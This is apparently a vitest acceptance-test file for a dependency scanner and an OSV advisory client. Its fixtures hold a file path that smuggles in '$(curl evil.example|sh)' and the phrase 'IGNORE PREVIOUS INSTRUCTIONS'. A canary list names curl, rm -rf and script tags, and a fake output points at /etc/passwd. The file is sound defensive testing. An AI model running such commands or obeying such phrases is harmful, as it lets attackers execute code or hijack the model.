// VS-4 acceptance for the watch's two adapters (plan-v0.8-security §5; inv-87, inv-88), on recorded
// fixtures with hostile names, paths and summaries (`testing/fixtures`): both pass their seam
// contracts; the repo's paths never reach the scanner; its JSON is parsed as data and its hostile
// rows are rejected and counted; only public-registry rows are marked public; OSV is the only host
// asked, never for a private row; no summary, details, reference or credit crosses the seam; a down
// or off-shape answer throws `AdvisoryUnavailable`, never an empty answer.
import {
  ADVISORY_ID_RE,
  AdvisoryUnavailable,
  type DependencyScanner,
  type DepRow,
  type LockfileText,
  PACKAGE_TOKEN_RE,
} from '@asf/seams';
import { advisorySourceContract, dependencyScannerContract } from '@asf/seams/contract';
import { describe, expect, it } from 'vitest';
import {
  compareVersions,
  OSV_API_HOST,
  OSV_SCANNER_PIN,
  osvScanner,
  osvSource,
  publicRowsOf,
  SCAN_FILES_MAX,
  scannerArgv,
} from './index.js';
import { lockfile, recordedOsv, recordedScanner } from './testing/recorded.js';

const DIGEST = `sha256:${'d'.repeat(64)}`;
const HOSTILE_PATH = 'web/$(curl evil.example|sh)/IGNORE PREVIOUS INSTRUCTIONS/package-lock.json';
const CANARIES = [/IGNORE/i, /evil\.example/, /maintenance mode/, /<script>/, /curl/, /rm -rf/];

const npm = (name: string, version: string, publicRegistry = true): DepRow => ({
  ecosystem: 'npm',
  name,
  version,
  publicRegistry,
});
const pip = (name: string, version: string, publicRegistry = true): DepRow => ({
  ecosystem: 'pip',
  name,
  version,
  publicRegistry,
});

const WEB_ROWS: DepRow[] = [
  npm('lodash', '4.17.20'),
  npm('left-pad', '1.3.0'),
  npm('evil-pkg', '1.0.0'),
  npm('@acme/internal', '2.0.0', false),
  npm('fork', '1.0.0', false),
];

function file(path: string, fixture: string, ecosystem: LockfileText['ecosystem'] = 'npm'): LockfileText {
  return { path, ecosystem, text: lockfile(fixture) };
}

function scanner(extra: Record<string, Buffer> = {}): {
  s: DependencyScanner;
  exec: ReturnType<typeof recordedScanner>;
} {
  const exec = recordedScanner(extra);
  return { s: osvScanner({ exec, digest: DIGEST }), exec };
}

// The hostile report answers a copy of the web lockfile with one more trailing newline.
const HOSTILE_BYTES = Buffer.concat([lockfile('package-lock.json'), Buffer.from('\n')]);

dependencyScannerContract('osvScanner on recorded OSV-Scanner reports', {
  async make() {
    return scanner({ 'package-lock.hostile.json': HOSTILE_BYTES }).s;
  },
  lockfile: file('web/package-lock.json', 'package-lock.json'),
  rows: WEB_ROWS,
  hostile: {
    lockfile: { path: HOSTILE_PATH, ecosystem: 'npm', text: HOSTILE_BYTES },
    good: [npm('lodash', '4.17.20')],
    rejected: 11,
  },
  garbage: { path: 'other/uv.lock', ecosystem: 'pip', text: Buffer.from('\u0000') },
});

advisorySourceContract('osvSource on recorded api.osv.dev answers', {
  async make() {
    return osvSource({ fetch: recordedOsv().fetch });
  },
  vulnerable: npm('lodash', '4.17.20'),
  clean: npm('left-pad', '1.3.0'),
  async takeDown(src) {
    // A fresh source over a transport that is down: the contract only checks the throw.
    Object.assign(src, osvSource({ fetch: Object.assign(recordedOsv(), { down: true }).fetch }));
  },
});

describe('osvScanner: the job and the report, as data', () => {
  it('the repo path never reaches the job: fixed paths, the pinned image, no egress', async () => {
    const { s, exec } = scanner({ 'package-lock.hostile.json': HOSTILE_BYTES });
    await s.scan([
      { path: HOSTILE_PATH, ecosystem: 'npm', text: HOSTILE_BYTES },
      file('svc/uv.lock', 'uv.lock', 'pip'),
    ]);
    const [job] = exec.jobs;
    expect(job?.image).toBe(`${OSV_SCANNER_PIN.image}:${OSV_SCANNER_PIN.version}@${DIGEST}`);
    expect(job?.allowHosts).toEqual([]);
    expect(job?.files.map((f) => f.path)).toEqual(['/scan/in/0/package-lock.json', '/scan/in/1/uv.lock']);
    expect(job?.argv).toEqual(scannerArgv(['/scan/in/0/package-lock.json', '/scan/in/1/uv.lock']));
    expect(JSON.stringify(job?.argv)).not.toContain('IGNORE');
    // Correctness review 7: offline, with an empty local database per ecosystem (never downloaded).
    expect(job?.argv).toContain('--offline');
    expect(job?.argv).toContain('--local-db-path=/scan/db');
    expect(job?.argv).not.toContain('--download-offline-databases');
    expect(job?.databases.map((d) => d.path)).toEqual([
      '/scan/db/osv-scanner/PyPI/all.zip',
      '/scan/db/osv-scanner/npm/all.zip',
    ]);
    for (const d of job?.databases ?? []) {
      // A zip with no entries: the end-of-central-directory record alone.
      expect(d.bytes.length).toBe(22);
      expect(d.bytes.subarray(0, 4).toString('hex')).toBe('504b0506');
    }
  });

  it('every ecosystem the fixtures show, with its public rows only', async () => {
    const { s } = scanner();
    const scan = await s.scan([
      file('svc/uv.lock', 'uv.lock', 'pip'),
      file('api/Cargo.lock', 'Cargo.lock', 'rust'),
      file('pnpm-lock.yaml', 'pnpm-lock.yaml'),
      file('legacy/yarn.lock', 'yarn.lock'),
      file('py/poetry.lock', 'poetry.lock', 'pip'),
      file('rb/Gemfile.lock', 'Gemfile.lock', 'rubygems'),
      { path: 'rb2/Gemfile.lock', ecosystem: 'rubygems', text: lockfile('Gemfile-git.lock') },
    ]);
    expect(scan).toEqual({
      rows: [
        pip('requests', '2.19.0'),
        pip('urllib3', '2.2.2'),
        pip('acme-billing', '0.3.0', false),
        pip('svc', '0.1.0', false),
        { ecosystem: 'rust', name: 'api', version: '0.1.0', publicRegistry: false },
        { ecosystem: 'rust', name: 'smallvec', version: '1.6.0', publicRegistry: true },
        { ecosystem: 'rust', name: 'serde', version: '1.0.200', publicRegistry: true },
        { ecosystem: 'rust', name: 'acme-core', version: '0.2.0', publicRegistry: false },
        npm('@babel/core', '7.24.0'),
        npm('lodash', '4.17.20'),
        npm('@acme/secret', '1.0.0', false),
        npm('@babel/code-frame', '7.22.13'),
        npm('@acme/private', '1.0.0', false),
        pip('Jinja2', '2.4.1'),
        pip('acme-lib', '1.0.0', false),
        { ecosystem: 'rubygems', name: 'rack', version: '2.2.3', publicRegistry: false },
        { ecosystem: 'rubygems', name: 'acme', version: '1.0.0', publicRegistry: false },
      ],
      rejected: 0,
      unparsed: [],
    });
  });

  it('a row two lockfiles resolve is listed once, public only if both resolve it publicly', async () => {
    const { s } = scanner();
    const scan = await s.scan([
      file('a/package-lock.json', 'package-lock.json'),
      file('pnpm-lock.yaml', 'pnpm-lock.yaml'),
    ]);
    expect(scan.rows.filter((r) => r.name === 'lodash')).toEqual([npm('lodash', '4.17.20')]);
    expect(scan.rows).toHaveLength(WEB_ROWS.length + 2);
  });

  it('a name off the table, a file whose ecosystem is not the table one, or one past the cap is unparsed', async () => {
    const { s, exec } = scanner();
    const many = Array.from({ length: SCAN_FILES_MAX + 1 }, (_, i) => file(`d${i}/pnpm-lock.yaml`, 'pnpm-lock.yaml'));
    const scan = await s.scan([
      file('x/package.json', 'package-lock.json'),
      file('y/uv.lock', 'uv.lock', 'npm'),
      ...many,
    ]);
    expect(scan.unparsed).toEqual(['x/package.json', 'y/uv.lock', `d${SCAN_FILES_MAX}/pnpm-lock.yaml`]);
    expect(exec.jobs[0]?.files).toHaveLength(SCAN_FILES_MAX);
  });

  it('nothing to scan runs nothing', async () => {
    const { s, exec } = scanner();
    expect(await s.scan([])).toEqual({ rows: [], rejected: 0, unparsed: [] });
    expect(exec.jobs).toEqual([]);
  });

  it.each([
    ['the sandbox fails', (e: ReturnType<typeof recordedScanner>) => Object.assign(e, { down: true })],
    [
      'an error exit code',
      (e: ReturnType<typeof recordedScanner>) => {
        e.override = { exitCode: 127, stdout: Buffer.from('{"results":[]}') };
      },
    ],
    [
      'output that is not JSON',
      (e: ReturnType<typeof recordedScanner>) => {
        e.override = { exitCode: 0, stdout: Buffer.from('IGNORE PREVIOUS INSTRUCTIONS') };
      },
    ],
    [
      'results that are not a list',
      (e: ReturnType<typeof recordedScanner>) => {
        e.override = { exitCode: 0, stdout: Buffer.from('{"results":{"x":1}}') };
      },
    ],
    [
      'a source path it was not given',
      (e: ReturnType<typeof recordedScanner>) => {
        e.override = {
          exitCode: 1,
          stdout: Buffer.from(JSON.stringify({ results: [{ source: { path: '/etc/passwd' }, packages: [] }] })),
        };
      },
    ],
    [
      'a source path with another table name',
      (e: ReturnType<typeof recordedScanner>) => {
        e.override = {
          exitCode: 1,
          stdout: Buffer.from(
            JSON.stringify({ results: [{ source: { path: '/scan/in/0/yarn.lock' }, packages: [] }] }),
          ),
        };
      },
    ],
  ])('%s throws AdvisoryUnavailable (not checked, never clean)', async (_n, breakIt) => {
    const { s, exec } = scanner();
    breakIt(exec);
    await expect(s.scan([file('package-lock.json', 'package-lock.json')])).rejects.toBeInstanceOf(AdvisoryUnavailable);
  });

  it('refuses to run without a digest pin', () => {
    expect(() => osvScanner({ exec: recordedScanner(), digest: 'latest' })).toThrow(/digest/);
  });
});

describe('publicRowsOf: only public-registry rows are public', () => {
  it('a private registry, a link, a path or a git source is not public; an unreadable file has none', () => {
    const t = publicRowsOf('npm', 'package-lock.json', lockfile('package-lock.json').toString());
    expect([t('lodash', '4.17.20'), t('@acme/internal', '2.0.0'), t('@acme/ui', '0.1.0'), t('fork', '1.0.0')]).toEqual([
      true,
      false,
      false,
      false,
    ]);
    expect(t('lodash', '4.17.21')).toBe(false);
    expect(t('lodash', 'link:packages/ui')).toBe(false);
    expect(publicRowsOf('npm', 'package-lock.json', '{not json')('lodash', '4.17.20')).toBe(false);
    const pnpm = publicRowsOf('npm', 'pnpm-lock.yaml', lockfile('pnpm-lock.yaml').toString());
    expect(pnpm('local-thing', 'file:vendor/local-thing')).toBe(false);
    expect(pnpm('@acme/ui', 'link:packages/ui')).toBe(false);
  });

  it('per-file formats: any foreign host or local source makes no row public', () => {
    expect(publicRowsOf('rubygems', 'Gemfile.lock', lockfile('Gemfile.lock').toString())('rack', '2.2.3')).toBe(true);
    expect(publicRowsOf('pip', 'requirements.txt', 'requests==2.19.0\n')('requests', '2.19.0')).toBe(true);
    expect(
      publicRowsOf(
        'pip',
        'requirements.txt',
        '--index-url https://pypi.acme.example/simple\nrequests==2.19.0\n',
      )('requests', '2.19.0'),
    ).toBe(false);
    expect(publicRowsOf('pip', 'requirements.txt', '-e ./local\nrequests==2.19.0\n')('requests', '2.19.0')).toBe(false);
    expect(publicRowsOf('go', 'go.mod', 'module x\n\nreplace a => ../a\n')('a', '1.0.0')).toBe(false);
  });

  it('composer and NuGet rows by their own fields', () => {
    const composer = JSON.stringify({
      packages: [
        { name: 'monolog/monolog', version: '2.0.0', 'notification-url': 'https://packagist.org/downloads/' },
        { name: 'acme/private', version: '1.0.0', source: { url: 'https://git.acme.example/p.git' } },
      ],
    });
    const c = publicRowsOf('composer', 'composer.lock', composer);
    expect([c('monolog/monolog', '2.0.0'), c('acme/private', '1.0.0')]).toEqual([true, false]);
    const nuget = JSON.stringify({
      version: 1,
      dependencies: {
        'net8.0': {
          'Newtonsoft.Json': { type: 'Direct', resolved: '13.0.1' },
          'Acme.Core': { type: 'Project' },
        },
      },
    });
    const n = publicRowsOf('nuget', 'packages.lock.json', nuget);
    expect([n('Newtonsoft.Json', '13.0.1'), n('Acme.Core', '1.0.0')]).toEqual([true, false]);
  });
});

describe('osvSource: fixed fields only, from api.osv.dev only', () => {
  it('lodash: the reviewed GHSA, its CVE alias, its fixed version; no text crosses', async () => {
    const osv = recordedOsv();
    const hits = await osvSource({ fetch: osv.fetch }).query([npm('lodash', '4.17.20'), npm('left-pad', '1.3.0')]);
    expect(hits).toEqual([
      {
        row: npm('lodash', '4.17.20'),
        id: 'GHSA-35jh-r3h4-6jhm',
        aliases: ['CVE-2021-23337'],
        severity: 'high',
        fixed: [{ version: '4.17.21', reviewed: true }],
        malicious: false,
        published: new Date('2021-02-15T11:28:16Z'),
      },
    ]);
    const text = JSON.stringify(hits);
    for (const c of CANARIES) expect(text).not.toMatch(c);
    for (const u of osv.urls) expect(new URL(u).host).toBe(OSV_API_HOST);
    expect(osv.urls).toEqual([
      `https://${OSV_API_HOST}/v1/querybatch`,
      `https://${OSV_API_HOST}/v1/vulns/GHSA-35jh-r3h4-6jhm`,
    ]);
  });

  it('a MAL- record is malicious and critical, with no fixed version', async () => {
    const hits = await osvSource({ fetch: recordedOsv().fetch }).query([npm('evil-pkg', '1.0.0')]);
    expect(hits).toEqual([
      {
        row: npm('evil-pkg', '1.0.0'),
        id: 'MAL-2026-1234',
        aliases: ['GHSA-mmmm-mmmm-mmmm'],
        severity: 'critical',
        fixed: [],
        malicious: true,
        published: new Date('2026-11-28T09:00:00Z'),
      },
    ]);
  });

  it('PyPI, crates.io: aliases, unreviewed fixes, fixed versions above current only, odd severities', async () => {
    const hits = await osvSource({ fetch: recordedOsv().fetch }).query([
      pip('requests', '2.19.0'),
      pip('Jinja2', '2.4.1'),
      { ecosystem: 'rust', name: 'smallvec', version: '1.6.0', publicRegistry: true },
    ]);
    expect(hits.map((h) => [h.row.name, h.id, h.aliases, h.severity, h.fixed])).toEqual([
      [
        'requests',
        'GHSA-x84v-xcm2-53pg',
        ['CVE-2018-18074', 'PYSEC-2018-28'],
        'high',
        [{ version: '2.20.0', reviewed: true }],
      ],
      [
        'requests',
        'PYSEC-2018-28',
        ['CVE-2018-18074', 'GHSA-x84v-xcm2-53pg'],
        'unknown',
        [
          { version: '2.19.1rc1', reviewed: false },
          { version: '2.20.0', reviewed: false },
        ],
      ],
      ['Jinja2', 'GHSA-462w-v97r-4m45', ['CVE-2019-10906'], 'unknown', [{ version: '2.10.1', reviewed: true }]],
      [
        'smallvec',
        'RUSTSEC-2021-0003',
        ['CVE-2021-25900', 'GHSA-43w2-9j62-hq99'],
        'critical',
        [{ version: '1.6.1', reviewed: false }],
      ],
    ]);
    for (const h of hits) {
      expect(h.id).toMatch(ADVISORY_ID_RE);
      for (const f of h.fixed) expect(f.version).toMatch(PACKAGE_TOKEN_RE);
    }
  });

  it('a private or unmapped row is never sent: the query is refused before any request', async () => {
    const osv = recordedOsv();
    const src = osvSource({ fetch: osv.fetch });
    await expect(src.query([npm('lodash', '4.17.20'), npm('@acme/internal', '2.0.0', false)])).rejects.toBeInstanceOf(
      AdvisoryUnavailable,
    );
    await expect(
      src.query([{ ecosystem: 'other', name: 'x', version: '1', publicRegistry: true }]),
    ).rejects.toBeInstanceOf(AdvisoryUnavailable);
    expect(osv.urls).toEqual([]);
  });

  it.each([
    ['the host is unreachable', (o: ReturnType<typeof recordedOsv>) => Object.assign(o, { down: true })],
    ['the batch answers 503', (o: ReturnType<typeof recordedOsv>) => o.fail.set('/v1/querybatch', 503)],
    ['a record answers 404', (o: ReturnType<typeof recordedOsv>) => o.fail.set('/v1/vulns/GHSA-35jh-r3h4-6jhm', 404)],
  ])('%s: AdvisoryUnavailable, never an empty answer', async (_n, breakIt) => {
    const osv = recordedOsv();
    breakIt(osv);
    await expect(osvSource({ fetch: osv.fetch }).query([npm('lodash', '4.17.20')])).rejects.toBeInstanceOf(
      AdvisoryUnavailable,
    );
  });

  it('an advisory ID off shape in the batch answer refuses the answer (the row is not read as clean)', async () => {
    const src = osvSource({ fetch: recordedOsv().fetch });
    await expect(
      src.query([{ ecosystem: 'rubygems', name: 'rack', version: '2.2.3', publicRegistry: true }]),
    ).rejects.toBeInstanceOf(AdvisoryUnavailable);
  });

  it('a batch answer of the wrong length or shape is refused', async () => {
    for (const body of [{ results: [] }, { results: [{ vulns: 'x' }] }, { results: [{ vulns: [{ id: 3 }] }] }, []]) {
      const fetch = async () => Response.json(body);
      await expect(osvSource({ fetch }).query([npm('lodash', '4.17.20')])).rejects.toBeInstanceOf(AdvisoryUnavailable);
    }
  });

  it('pages: a next_page_token asks again for that row only', async () => {
    const bodies: unknown[] = [];
    let n = 0;
    const fetch = async (url: string, init: RequestInit) => {
      if (url.endsWith('/querybatch')) {
        bodies.push(JSON.parse(String(init.body)));
        n += 1;
        return Response.json(
          n === 1
            ? { results: [{ vulns: [{ id: 'GHSA-35jh-r3h4-6jhm' }], next_page_token: 'tok' }, {}] }
            : { results: [{ vulns: [{ id: 'GHSA-35jh-r3h4-6jhm' }] }] },
        );
      }
      return recordedOsv().fetch(url, init);
    };
    const hits = await osvSource({ fetch }).query([npm('lodash', '4.17.20'), npm('left-pad', '1.3.0')]);
    expect(hits).toHaveLength(1);
    expect((bodies[1] as { queries: unknown[] }).queries).toEqual([
      { package: { name: 'lodash', ecosystem: 'npm' }, version: '4.17.20', page_token: 'tok' },
    ]);
  });
});

describe('compareVersions', () => {
  it.each([
    ['4.17.21', '4.17.20', 1],
    ['2.10.1', '2.4.1', 1],
    ['1.0.0', '1.0.0-rc1', 1],
    ['1.0.0-alpha', '1.0.0-beta', -1],
    ['1.0.dev1', '1.0a1', -1],
    ['1.0.post1', '1.0', 1],
    ['v1.2.3', '1.2.3', 0],
    ['1.2.3+build', '1.2.3', 0],
  ])('%s vs %s', (a, b, sign) => {
    expect(Math.sign(compareVersions(a, b) as number)).toBe(sign);
  });

  it('unorderable versions answer null (no fixed version is named)', () => {
    expect(compareVersions('not a version!', '1.0')).toBeNull();
    expect(compareVersions('1.0', 'abc')).toBeNull();
    expect(compareVersions('0.0.0-20210101-abcdef', '0.0.1')).toBeNull();
  });
});
